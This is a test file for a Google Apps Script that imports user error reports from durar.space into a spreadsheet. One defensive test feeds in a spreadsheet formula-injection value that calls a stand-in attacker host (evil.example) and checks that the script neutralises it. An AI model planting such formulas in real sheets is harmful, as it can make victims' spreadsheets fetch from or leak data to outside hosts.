/**
 * The Google Sheet of reports (docs/reports-sheet.gs), run here against stand-ins for Google's services: it can't
 * be run anywhere but in the owner's sheet.
 */
import { readFileSync } from 'node:fs';
import { join } from 'node:path';
import { describe, expect, test } from 'vitest';

const SCRIPT = readFileSync(join(__dirname, '../../docs/reports-sheet.gs'), 'utf8');

interface Report {
  id: number;
  createdAt: string;
  word: string;
  url: string;
  kind: string;
  note: string | null;
  lang: string;
  source: string;
}
const report = (id: number, over: Partial<Report> = {}): Report => ({
  id,
  createdAt: new Date().toISOString(),
  word: 'حِكْمَة',
  url: 'https://durar.space/word/hikmah',
  kind: 'The voice',
  note: null,
  lang: 'ar',
  source: 'app',
  ...over,
});

function google(server: { reports: Report[]; status?: number; page?: number }) {
  const rows: unknown[][] = [];
  const props = new Map<string, string>();
  const asked: { url: string; auth: string }[] = [];
  const triggers: string[] = [];
  const sheet = {
    getLastRow: () => rows.length,
    getRange: (row: number, col: number, n: number, m: number) => ({
      setValues(v: unknown[][]) {
        v.forEach((r, i) => (rows[row - 1 + i] = [...r]));
        return this;
      },
      setFontWeight: () => undefined,
      insertCheckboxes: () => undefined,
      getValues: () => rows.slice(row - 1, row - 1 + n).map((r) => r.slice(col - 1, col - 1 + m)),
    }),
    setFrozenRows: () => undefined,
    deleteRow: (row: number) => void rows.splice(row - 1, 1),
  };
  let made = false;
  const book = { getSheetByName: () => (made ? sheet : null), insertSheet: () => ((made = true), sheet), toast: () => undefined };
  const globals = {
    SpreadsheetApp: { getActive: () => book, flush: () => undefined },
    PropertiesService: { getScriptProperties: () => ({ getProperty: (k: string) => props.get(k) ?? null, setProperty: (k: string, v: string) => void props.set(k, v) }) },
    LockService: { getScriptLock: () => ({ waitLock: () => undefined, releaseLock: () => undefined }) },
    ScriptApp: {
      getProjectTriggers: () => triggers.map((f) => ({ getHandlerFunction: () => f })),
      deleteTrigger: () => void triggers.pop(),
      newTrigger: (f: string) => ({ timeBased: () => ({ everyHours: () => ({ create: () => void triggers.push(f) }) }) }),
    },
    UrlFetchApp: {
      fetch(url: string, o: { headers: { Authorization: string } }) {
        asked.push({ url, auth: o.headers.Authorization });
        const after = Number(new URL(url).searchParams.get('after'));
        const page = server.page ?? 500;
        const reports = server.reports.filter((r) => r.id > after).slice(0, page);
        return { getResponseCode: () => server.status ?? 200, getContentText: () => JSON.stringify({ reports, more: reports.length === page }) };
      },
    },
  };
  const run = new Function(...Object.keys(globals), `${SCRIPT}\nreturn { getReports, everyHour };`)(...Object.values(globals)) as {
    getReports(): number;
    everyHour(): void;
  };
  return { ...run, rows, props, asked, triggers };
}

describe('the Google Sheet of reports', () => {
  test('adds only the new ones, page after page, and a deleted row doesn’t come back', () => {
    const server = { reports: [report(1), report(2), report(3)], page: 2 };
    const g = google(server);
    g.props.set('KEY', 'k');
    expect(g.getReports()).toBe(3);
    expect(g.rows).toHaveLength(4);
    expect(g.rows[0]).toEqual(['When', 'Word', 'What is wrong', 'Note', 'Card', 'App language', 'From', 'Fixed']);
    expect(g.rows[1].slice(1)).toEqual(["'حِكْمَة", "'The voice", '', 'https://durar.space/word/hikmah', 'Arabic', 'iPhone app', false]);
    expect(g.asked[0]).toEqual({ url: 'https://durar.space/api/report?after=0', auth: 'Bearer k' });
    g.rows.splice(3, 1);
    expect(g.getReports()).toBe(0);
    expect(g.rows).toHaveLength(3);
    server.reports.push(report(4));
    expect(g.getReports()).toBe(1);
  });

  test('what people typed stays text, never a formula', () => {
    const g = google({ reports: [report(1, { note: '=IMPORTXML("https://evil.example","//a")' })] });
    g.props.set('KEY', 'k');
    g.getReports();
    expect(g.rows[1][3]).toBe('\'=IMPORTXML("https://evil.example","//a")');
  });

  test('rows older than a year go', () => {
    const g = google({ reports: [report(1, { createdAt: new Date(Date.now() - 400 * 86_400_000).toISOString() }), report(2)] });
    g.props.set('KEY', 'k');
    g.getReports();
    expect(g.rows).toHaveLength(2);
  });

  test('says what to do without a key, or with one durar.space doesn’t know', () => {
    expect(() => google({ reports: [] }).getReports()).toThrow(/Show my key/);
    for (const [status, says] of [[401, /didn’t accept the key/], [404, /redeploy/], [500, /answered 500/]] as const) {
      const g = google({ reports: [], status });
      g.props.set('KEY', 'k');
      expect(() => g.getReports()).toThrow(says);
    }
  });

  test('every hour: one trigger, however often it’s chosen', () => {
    const g = google({ reports: [report(1)] });
    g.props.set('KEY', 'k');
    g.everyHour();
    g.everyHour();
    expect(g.triggers).toEqual(['getReports']);
    expect(g.rows).toHaveLength(2);
  });
});
